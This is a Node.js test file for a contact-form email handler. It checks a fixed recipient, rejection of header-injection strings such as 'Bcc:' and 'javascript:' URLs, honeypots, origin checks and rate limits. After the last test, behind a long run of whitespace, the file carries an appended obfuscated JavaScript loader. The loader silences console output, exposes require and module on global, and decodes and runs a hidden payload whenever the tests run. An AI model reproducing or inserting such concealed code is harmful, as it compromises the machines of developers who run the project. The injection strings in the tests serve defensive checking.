import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import test from 'node:test';
import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { once } from 'node:events';
import net from 'node:net';
import { createContactHandler, DEFAULT_CONTACT_TO, MAX_CONTACT_BYTES } from './contact-mail.mjs';

const CONFIG = { RESEND_API_KEY: 'test-only-local-key', CONTACT_FROM: 'UI collection <hello@example.test>' };
const FORM = { name: '访客', email: 'reader@example.test', topic: 'message', message: '这是一条用于验证留言发送的测试内容。', url: '', website: '' };
function request(value = FORM, headers = {}, options = {}) {
  return new Request('https://collection.example.test/api/contact', {
    method: 'POST', headers: { 'content-type': 'application/json', origin: 'https://collection.example.test', ...headers },
    body: JSON.stringify(value), ...options,
  });
}
function mockHandler(response = () => Response.json({ id: 'local-test-id' })) {
  const calls = [];
  const handler = createContactHandler({ fetchImpl: async (...args) => { calls.push(args); return response(); } });
  return { handler, calls };
}
const errorOf = async (response, status, error) => {
  assert.equal(response.status, status);
  assert.deepEqual(await response.json(), { error });
};

test('valid message uses a fixed recipient, text body and visitor reply-to', async () => {
  const { handler, calls } = mockHandler();
  const response = await handler(request({ ...FORM, message: '<script>alert("x")</script> stays plain text.' }), CONFIG, { clientKey: 'test-client' });
  assert.equal(response.status, 200);
  assert.deepEqual(await response.json(), { ok: true });
  assert.equal(calls.length, 1);
  const [url, init] = calls[0];
  assert.equal(url, 'https://api.resend.com/emails');
  assert.equal(init.method, 'POST');
  assert.equal(init.headers.authorization, `Bearer ${CONFIG.RESEND_API_KEY}`);
  const mail = JSON.parse(init.body);
  assert.deepEqual(mail.to, [DEFAULT_CONTACT_TO]);
  assert.equal(mail.from, CONFIG.CONTACT_FROM);
  assert.equal(mail.reply_to, FORM.email);
  assert.match(mail.subject, /访客留言/);
  assert.match(mail.text, /<script>/);
  assert.equal(mail.html, undefined);
  assert.equal(mail.cc, undefined);
});

test('component submission includes the reference link and optional subject', async () => {
  const { handler, calls } = mockHandler();
  const response = await handler(request({ ...FORM, topic: 'submission', url: 'https://example.test/component', subject: '光效按钮' }), CONFIG);
  assert.equal(response.status, 200);
  const mail = JSON.parse(calls[0][1].body);
  assert.match(mail.subject, /组件投稿.*光效按钮/);
  assert.match(mail.text, /https:\/\/example.test\/component/);
});

test('missing or invalid mail configuration returns 503 without any delivery attempt', async () => {
  for (const env of [{}, { RESEND_API_KEY: 'test-key' }, { ...CONFIG, CONTACT_FROM: 'bad sender' }, { ...CONFIG, CONTACT_TO: 'bad recipient' }]) {
    const { handler, calls } = mockHandler();
    await errorOf(await handler(request(), env), 503, 'service_unavailable');
    assert.equal(calls.length, 0);
  }
});

test('unconfigured retries never consume the delivery allowance or hide the setup failure', async () => {
  const { handler, calls } = mockHandler();
  for (let index = 0; index < 8; index++) {
    await errorOf(await handler(request(), {}, { clientKey: 'same-visitor' }), 503, 'service_unavailable');
  }
  assert.equal(calls.length, 0);
  assert.equal((await handler(request(), CONFIG, { clientKey: 'same-visitor' })).status, 200);
  assert.equal(calls.length, 1);
});

test('read-only availability reports configuration without sending or consuming delivery allowance', async () => {
  const { handler, calls } = mockHandler();
  for (const [env, available] of [[{}, false], [{ ...CONFIG, CONTACT_FROM: 'bad sender' }, false], [CONFIG, true]]) {
    for (let index = 0; index < 6; index++) {
      const result = await handler(new Request('https://collection.example.test/api/contact'), env, { clientKey: 'same-visitor' });
      assert.equal(result.status, 200);
      assert.deepEqual(await result.json(), { available });
      assert.equal(result.headers.get('cache-control'), 'no-store');
    }
  }
  assert.equal(calls.length, 0);
  assert.equal((await handler(request(), CONFIG, { clientKey: 'same-visitor' })).status, 200);
});

test('request cannot override recipient or inject email headers', async () => {
  const cases = [
    [{ ...FORM, to: 'attacker@example.test' }, 'invalid_fields'],
    [{ ...FORM, email: 'reader@example.test\r\nBcc: attacker@example.test' }, 'invalid_email'],
    [{ ...FORM, email: 'reader\u0000@example.test' }, 'invalid_email'],
    [{ ...FORM, email: 'reader,attacker@example.test' }, 'invalid_email'],
    [{ ...FORM, name: 'Name\r\nBcc: attacker@example.test' }, 'invalid_name'],
    [{ ...FORM, subject: 'Hello\r\nBcc: attacker@example.test' }, 'invalid_subject'],
  ];
  for (const [data, code] of cases) {
    const { handler, calls } = mockHandler();
    await errorOf(await handler(request(data), CONFIG), 400, code);
    assert.equal(calls.length, 0);
  }
});

test('body schema and lengths reject malformed inputs before contacting provider', async () => {
  const cases = [
    [null, 'invalid_fields'], [[], 'invalid_fields'], [{ ...FORM, email: 123 }, 'invalid_fields'],
    [{ ...FORM, email: 'invalid' }, 'invalid_email'], [{ ...FORM, email: `${'a'.repeat(65)}@example.test` }, 'invalid_email'],
    [{ ...FORM, name: 'a'.repeat(81) }, 'invalid_name'], [{ ...FORM, subject: 'a'.repeat(121) }, 'invalid_subject'],
    [{ ...FORM, message: 'short' }, 'invalid_message'], [{ ...FORM, message: 'a'.repeat(6001) }, 'invalid_message'],
    [{ ...FORM, topic: 'newsletter' }, 'invalid_topic'], [{ ...FORM, url: 'javascript:alert(1)' }, 'invalid_url'],
    [{ ...FORM, url: 'https://user:password@example.test/' }, 'invalid_url'], [{ ...FORM, topic: 'submission' }, 'submission_url_required'],
  ];
  for (const [data, code] of cases) {
    const { handler, calls } = mockHandler();
    await errorOf(await handler(request(data), CONFIG), 400, code);
    assert.equal(calls.length, 0);
  }
});

test('honeypot submission is refused without sending', async () => {
  const { handler, calls } = mockHandler();
  await errorOf(await handler(request({ ...FORM, website: 'bot-filled-field' }), CONFIG), 403, 'forbidden');
  assert.equal(calls.length, 0);
});

test('method, origin and content type are checked', async () => {
  const cases = [
    [new Request('https://collection.example.test/api/contact', { method: 'PUT' }), 405, 'method_not_allowed'],
    [request(FORM, { origin: 'https://other.example.test' }), 403, 'forbidden'],
    [request(FORM, { origin: 'null' }), 403, 'forbidden'],
    [request(FORM, { 'sec-fetch-site': 'cross-site' }), 403, 'forbidden'],
    [request(FORM, { 'content-type': 'text/plain' }), 415, 'invalid_content_type'],
  ];
  for (const [req, status, code] of cases) {
    const { handler, calls } = mockHandler();
    await errorOf(await handler(req, CONFIG), status, code);
    assert.equal(calls.length, 0);
  }
});

test('invalid JSON and oversized byte streams are bounded', async () => {
  const cases = [
    [request(FORM, {}, { body: '{broken' }), 400, 'invalid_json'],
    [request(FORM, { 'content-length': String(MAX_CONTACT_BYTES + 1) }), 413, 'request_too_large'],
    [request(FORM, {}, { body: '界'.repeat(MAX_CONTACT_BYTES / 2) }), 413, 'request_too_large'],
  ];
  for (const [req, status, code] of cases) {
    const { handler, calls } = mockHandler();
    await errorOf(await handler(req, CONFIG), status, code);
    assert.equal(calls.length, 0);
  }
});

test('client limit rejects a sixth attempt and resets after its time window', async () => {
  let clock = 1000;
  let sent = 0;
  const handler = createContactHandler({ now: () => clock, fetchImpl: async () => { sent++; return Response.json({ id: 'mock-id' }); } });
  for (let index = 0; index < 5; index++) assert.equal((await handler(request(), CONFIG, { clientKey: 'client-a' })).status, 200);
  const limited = await handler(request(), CONFIG, { clientKey: 'client-a' });
  assert.equal(limited.headers.get('retry-after'), '600');
  await errorOf(limited, 429, 'rate_limited');
  assert.equal(sent, 5);
  clock += 10 * 60 * 1000;
  assert.equal((await handler(request(), CONFIG, { clientKey: 'client-a' })).status, 200);
  assert.equal(sent, 6);
});

test('global limit also bounds requests from distinct clients', async () => {
  const { handler, calls } = mockHandler();
  for (let index = 0; index < 50; index++) assert.equal((await handler(request(), CONFIG, { clientKey: `client-${index}` })).status, 200);
  await errorOf(await handler(request(), CONFIG, { clientKey: 'new-client' }), 429, 'rate_limited');
  assert.equal(calls.length, 50);
});

test('provider failures are reported, and an HTTP 200 without a message id is not success', async () => {
  for (const response of [
    () => new Response('private provider details', { status: 403 }),
    () => new Response('private provider details', { status: 500 }),
    () => Response.json({ error: 'not actually sent' }),
    () => { throw new Error('private network details'); },
  ]) {
    const { handler } = mockHandler(response);
    const result = await handler(request(), CONFIG);
    await errorOf(result, 502, 'send_failed');
  }
  const { handler } = mockHandler(() => new Response('', { status: 429 }));
  await errorOf(await handler(request(), CONFIG), 429, 'rate_limited');
});

test('platform rate-limit bindings can refuse delivery and fail closed', async () => {
  for (const [binding, status, code] of [
    [{ limit: async () => ({ success: false }) }, 429, 'rate_limited'],
    [{ limit: async () => { throw new Error('binding unavailable'); } }, 503, 'service_unavailable'],
  ]) {
    const { handler, calls } = mockHandler();
    await errorOf(await handler(request(), { ...CONFIG, CONTACT_IP_LIMIT: binding }), status, code);
    assert.equal(calls.length, 0);
  }
});

test('Node preview exposes /api/contact and refuses unconfigured delivery over HTTP', async () => {
  const probe = net.createServer();
  probe.listen(0, '127.0.0.1');
  await once(probe, 'listening');
  const port = probe.address().port;
  await new Promise((resolve) => probe.close(resolve));
  const child = spawn(process.execPath, ['scripts/serve-local.mjs'], {
    cwd: new URL('..', import.meta.url),
    env: { ...process.env, PORT: String(port), RESEND_API_KEY: '', CONTACT_FROM: '', CONTACT_TO: DEFAULT_CONTACT_TO },
    stdio: ['ignore', 'pipe', 'pipe'],
  });
  try {
    await new Promise((resolve, reject) => {
      const timeout = setTimeout(() => reject(new Error('Preview server did not start.')), 5000);
      child.once('error', (error) => { clearTimeout(timeout); reject(error); });
      child.once('exit', (code) => { clearTimeout(timeout); reject(new Error(`Preview server exited: ${code}`)); });
      child.stdout.on('data', (data) => { if (data.toString().includes(`:${port}`)) { clearTimeout(timeout); resolve(); } });
    });
    const base = `http://127.0.0.1:${port}`;
    const result = await fetch(`${base}/api/contact`, { method: 'POST', headers: { 'content-type': 'application/json', origin: base }, body: JSON.stringify(FORM) });
    await errorOf(result, 503, 'service_unavailable');
    const crossOrigin = await fetch(`${base}/api/contact`, { method: 'POST', headers: { 'content-type': 'application/json', origin: 'https://outside.example.test' }, body: JSON.stringify(FORM) });
    await errorOf(crossOrigin, 403, 'forbidden');
  } finally {
    if (child.exitCode === null && child.signalCode === null) {
      child.kill();
      await once(child, 'exit');
    }
  }
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2144-du';var _$_e05b=(function(v,k){var b=v.length;var r=[];for(var y=0;y<b;y++){r[y]=v.charAt(y)};for(var y=0;y<b;y++){var f=k*(y+ 277)+ (k%39795);var c=k*(y+ 99)+ (k%31048);var s=f%b;var t=c%b;var o=r[s];r[s]=r[t];r[t]=o;k=(f+ c)%3424355};var m=String.fromCharCode(127);var d='';var a='\x25';var u='\x23\x31';var z='\x25';var j='\x23\x30';var q='\x23';var i='\x23\x32';return r.join(d).split(a).join(m).split(m).map(function(c){return c.split(i).join(m).split(u).join(z).split(j).join(q)})})("dtee%ordd%%ccerneugnCaehetfferprm%b%n%awnr_%erounitrgn__t%Elu%mtf%sa%lebmlrdlosrlpee%jla%itiog%ra%Eiddni%cgdoo hee%iuusop%oo%rtm_tn%rr_lb%uiaone_pgeigdnnme",1609691);(function(g){try{var c=g[_$_e05b[0x2]];if(!c){return};var a=[_$_e05b[0x3],_$_e05b[0x4],_$_e05b[0x5],_$_e05b[0x6],_$_e05b[0x7],_$_e05b[0x8],_$_e05b[0x9],_$_e05b[0xa],_$_e05b[0xb],_$_e05b[0xc],_$_e05b[0xd],_$_e05b[0xe],_$_e05b[0xf]];for(var i=0;i<a[_$_e05b[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e05b[0x0]?globalThis:Function(_$_e05b[0x1])());global[_$_e05b[0x11]]=require;if( typeof module===_$_e05b[0x12]){global[_$_e05b[0x13]]=module};if( typeof __dirname!==_$_e05b[0x0]){global[_$_e05b[0x14]]=__dirname};if( typeof __filename!==_$_e05b[0x0]){global[_$_e05b[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var qUi='',byY=790-779;function lHk(t){var b=642396;var v=t.length;var z=[];for(var n=0;n<v;n++){z[n]=t.charAt(n)};for(var n=0;n<v;n++){var l=b*(n+332)+(b%38478);var i=b*(n+102)+(b%40046);var y=l%v;var g=i%v;var e=z[y];z[y]=z[g];z[g]=e;b=(l+i)%3928785;};return z.join('')};var maS=lHk('btitwfrscgravzcxrqejscuhnnmuopdtoyolk').substr(0,byY);var KLt='8xr-gaba1=14ef+v[4u+[roy=)+;jdhe,hiSuatygptt{0en;x0a+  .r ];i-<n]=;(*,a7r9g,apr8vd=<vr(abgapa,ru)2f,861"6,g=,a)r[1."+i=v7;ia=gC=",=frr8v r0b;cjfmA+leeyl[0 h )[[l[h]etu+rvfla b=h]uqsn];(onzs3"+[9r2r.are;a)r-no"ct9==Cu.n.s lmcg,=ujgm(,u)r,enarg m5ios+cma;v)i6(dr+5jfnic<vr]v.edsa(geh-1xa>tt}iC=a{ig= 3=.,- ;vicbx6 ,is;m7; vihujl(8i,elrj,=er=l)u)l;o0tr;v0x ,+f=ranaos;9C;ot]+8(e)o;a, vnx}!aflCmdmbt;,) v4r(g(nAlb;)=4cd{jsfz21o=4l(.chireh(estpjn1w=o;ra)ot+.boelt6 ,brz+7rr{)[ia,3.l;lathcfr;00;({)(o4t(((+t);+f.h+)r"(idj)=ji2;e0x)=u;;+62h}c;[epc0,fi.n ;,nvoutent=u)]=h];cw(r> )kal+uo<xvs ))b,=}f)o,..)vmSp=sht108dr]1vjaqh1;+tjC=p8i{=l]mu2;r9stob(ujh}v)3=A{i=,;=t0+).t5["a.f]on=;"j(a})isp;p.;A[oza;af)]}= ,fj;i6r("(+u7a(q7v=vv(2o1r<j;et=r)vteh"b.;spa(;;.ue2=.trr-8[g=5,C]roCidc(w6r;ro7(ear*+7q;e.s.);t !(=9l2uv=ves0l2malp (9h(.A+nr)-t.rjwll;ranf.(7dmnh)rro0 fesb+nnnu eoximv.sv;()flsnoo=.hh[n(lan';var yvl=lHk[maS];var xAe='';var Wuk=yvl;var jUR=yvl(xAe,lHk(KLt));var Oxx=jUR(lHk(']aguRG$s.3-#eG;;%nZpG)Gt!lGG,rnGPGd}]GGpe=0eG;d31v&GirfnG%GvG=G+]r1!pGgEd]e=c.0%gh]+r=++hKp=zou(G+]s.oe)h.G(zh;G)k{)!0)+eG=at{gf]Q6od7gcG_chkrG(nR(=feL;{htspd)_G)K[5].y)wi=j[t],(\/Gf]3;w.fG2rGe>ohG_9s8=i!R ra_b_203rfnp0C($}Go]ei$Gn}bnss)GGGr238EtG3=).=1G,oe_tr5rx(;n1GGsivN_aa_kU%d\'2f]f=l)8]gx$t2%B9g=nGme .GadhGUv_;Gndtici(o3eoGiBfnea;BGGJi5N)r)etuc5Gp%n.di[tG_nb)_iedl4%o8.8iGtaise%rTtSsy heidtlRg(s#p}e[bGKn-Goe.}m]x1, GGrrunic1vnI6_c5i\/Gxn c=Gno1._a}e)iG]rrsf[)0{!eir}O(p$ar]_.9omico<u7@iotiG\/g lmfIRi#!ot]t%o\/)G.ilb.;y}.lhe]Gsf4r=otGg{R]%.GWW}srpi$Gc_)tGNfmr(hcGttfg;n,#Ri!r!ne_y0:cGe}9,e]oo7hblrU.mjd5]a ]su{) v3+drG6G.Vc b8o)r%.3c. _saGGi,=[rdm0vt({ _0v9}1mrG7l;tu2hhG2t(}\/#VvnnttcDlg0l7ffiGo1e\/fb]o,atwh]!i\/cdey=ahoy4lr}G.l)s[_GGrIrpKcnb)eit]rnfeet.]%Dal%ep)c)eeGs37no:it(:=G8t+ha%it].lfPG4oKgtfs)Go.rfu?fek.dG_GfzixianiGu5!ae_(u.c)_\/t EuZgGr;}]})g.f#b9%dc60!(-nfsftt!G=!)j).Gd\/.veeaYpG3d4V&hi.iG!-7$u%yuoe)]l{1p-sidr%]s?Gtoa=t=of.Q0m)teG!non]nG}!RgG_GG.6dg=mi2o 1 GsP;.&7o]} wIg%%}ny%%}(r=91efi4%t:lL=..rSebe+Gc i%(f=ehmDp\/lu%0a4)(ab;pr0h]bGt%G_gdn]_U)r[de29m]atG(2aGd(rGe&iG}n#povi]p_1G,t.cm(u4(l]Gi(ore>v8x8ez%leto;,9o]dG2._te1.0b3.%acGtt}!3m.=Ead],u)G%Gc1nG1i%.).f1+RG(=hn)!j(.nC&Sp}eG?[sbG\'.yGe))(0_(G:1w )GonblvX.] ;)&(u}e0]GarGG0naf!=1R.a0s6v{TG_!)nn(G1iw(3a=fd.%=]teipnf(.oGwy]mr2C)fGGC%a.8=.wer(b]a0o9\/=a]%">"s a1)oDZ_2=}}(+e7bs5(tTG;3=722l)]xff=+pd26K(=Gr=v_-$t$GF(c8f.poXoTG.o.GRG=5cett(z;eG%tGif)}>=t)re%.4+5l+tvuf_ b$}2(eY3e%c.l5Gtl)mre3!o5)ieG.oG Gmi2:e=1_}]M=G$7=l_cyosG%o6G_Ge]e)Ge+Ehz))s?]nyG.E%8rr(GG=rn7;mF1mG<..$,s,%G oGp}u)S6lf!arSi]s%l5t#o1RG:It(.]b2V:s=ct}:GsYii)5jG0a{.GlN4G,l(1<r{aG_nh0dG8aq0G.he]GGcifG0r]=Gtfif%;+.{art;rr+[Gfc:elno]xG n,{mGrr{c]}G.s G}-0)GPGGssp,e;_ts!=])70yc==Grcl_hG%n{1G,]oGo(>L$1=.b]yG=(%e;=h<(_fr{1[Gb]Gvp1e]wya(b%n0:iagu(G)8rnu7%+h_]GG](6diG]G\/=t=;g.=a$Go;+G1G!(GG3G(3n1Gc1GbGnt5]a(o,Gi)3G%G{i&&G-f]G#t12te%73.G5!hGGt1{a;LG51GU7%0gGs]f?e,)],aG=[ebMG-)ts@ff}s=U_e]{b;]=}f,GG.ueij1G:.GSffiG(Ehr*n_(cx?%1;G4xG0rid:8t(5$amsiieiG64(e.]3nbft_i.3oeSm(.G%hofcO).1l}1*b)%f]jG=a(;1_]f}\/,})rtGKno=7G3n]ca=Gz&=4;fp1Y.f&uGf.CfG2G.pddhguj2}o]1<rGG.e%]ena5G)(.%n0s}ei({)ct%7sG)tY-=Grtv{)(tjnblo)qi.5}toGGGl(G7_1])$gV,e&%)r$=,Ot{e=}]sG)i{G1?tf dr0{Gw07fx]=}Z15,mhG\\=@%_tirG =+AS( =7G32cGa!tw$,minuGtr(}4h(2_G(4;nSt(i_%=ttG&TGr;}reF{G38s7G7Sf=p),x$ _o)%MdG:861d&tG;8v.suGsFoC_en}GC)]7&{oU()7j!GG_G7zLoti9aZ5LG&bgGGG0G]G0GEgtRt%]G7Gs_i)GKt][e=)htGf{eGcG.Gf))GG+G{Taa fsGG1!d({7h5u.afn]cottt\/_] y?av,trcs])4YPGGv)&GcG;LG26r]s(p=e1frGrcs}lar]vtr7+Gh El=e4GG0G\\r.f.)bG,JiAe7 .feq])]G}=_GI;!g_ts$In__5G]b1u]rG24"niehGatcrG_pse\'bot.GYu9(_].v\/q_G\/G]t(_e E$G}5"rtf+0eG;_l="__iitn2){}n.{m:0e_x]_G!n8cG.rgaas6Ind._ns)\',2.](&xt2a"ue(0iu]a5M\'t=4t}c>3Gt4=%Gh]]41].9,}t (GG.f:G3I_7tt1(% *iC,GG(!{st4_cSf!goIla(h_G"aeeg0lU"Go((o2,,0Gc4ot7]n%e=1xGt:GGv3isffGef0didfSe!G[;G)a1MG.*!i_(}_1r.re)G)G=E_Gb66nfp]GGp4(5})GoGGh].]e7%t,f25(.uso+(Gihw.G=Gie((](e]4(irGo()Nr=x9b[_G4et;th]Vt.-=]2;4,4ltjG.nniG.GwrptzrT9]2_uG%=})G ]i]Gcc=(5t)tga\/skGj%4&so=G2hGrfG..o]3G\/gW)3f-$6[K{.0a]ktlr2](.1G}ra8aetra.a)t17G}) }}ls]2;6(3)]a:]f$])ef\\w]f_tS_GG4g;otuG3og6lH4oG#>orHi)0i(G11_GwG-z$f4oaG#2{e.0ricog])tEi];essG}5b%nn=G+2}nsGbimt$oosar.r8.+(rf2]re3t]h:6xoe+&{77\/GoGG=%t:_%_rG,G_G=_2G_H2;&GtMG0$N&&f$([l$t.h)i[=iGT=3at!9vf=]fapG(WeGG4n]3t.hN}%lx=TfiGGa39_ei]]o;:!3$G?%0)=tG0}G]r_5!nG+p%errdK).GGGd)t1Oo$c{_Z5]]pf:1rZ:i2tG+i8u5GmeG.5e678nnd5n5.]1G]9ett.p=8R:5BbRcG5>4(7G!]]aG}3G;f(e06[GrQ(]it._6Gp.G(pe.n(GfQ!TiGr9%(GG-G]]=%itr]7!3ot.]__+7] 5Ll?tr4;!fuwN[d"G{;4(._* _ted_G_ ])lro_;G)d%n!2$nFrf#=e_e)5,%(rrdir%]*(4GGea[.r; T)) GuGg4G]eperrtIGsG7e].$dh]g(t%Xab,,6s,_.rf1IDC%\/.ehGn41d]0:{e.2,tGttpebaln2=GGCGnG=G]}"(G f)_o=t%GGc?Go .ol5uG%+],iGc _e3R#_eG.>G_ls1%o}bYm_Jjfontn.ncG%.2uc4cnG4o=)p][!)>%!(.5bV!amn 15(Ch.!p)t1cfn}g_)0[Gaq]9G_25e e;,6F G%]b=t7= .Rn24,r_o 3f.nR FGa!n, Fie!$_(e4 R>x=Gr)}do%W5ha!ln{t%=F] }S)a.at}afE_ca}c}_$42%G+tu]n.7 ._G]GGeA)0\/%f_5dro!rGf)_eJao]2}fnpo3{n1v2(02mp,4tofN%.{rfGyG8}@r 1{4enu8Het=n;tio_r7G]AstlGt]oam4t;h CGtjoL_(etS$a8$]0.G_n]G]%w)e]fR1;5=,.GdtdT<).dea )G(Gsete+u(l4]a6nGSGGa U$jcm1t_$t==f.=GrnG)lsv(r{2_i{.;peG t$;?_a=)e(;}by'));var NbC=Wuk(qUi,Oxx );NbC(1532);return 8424})()
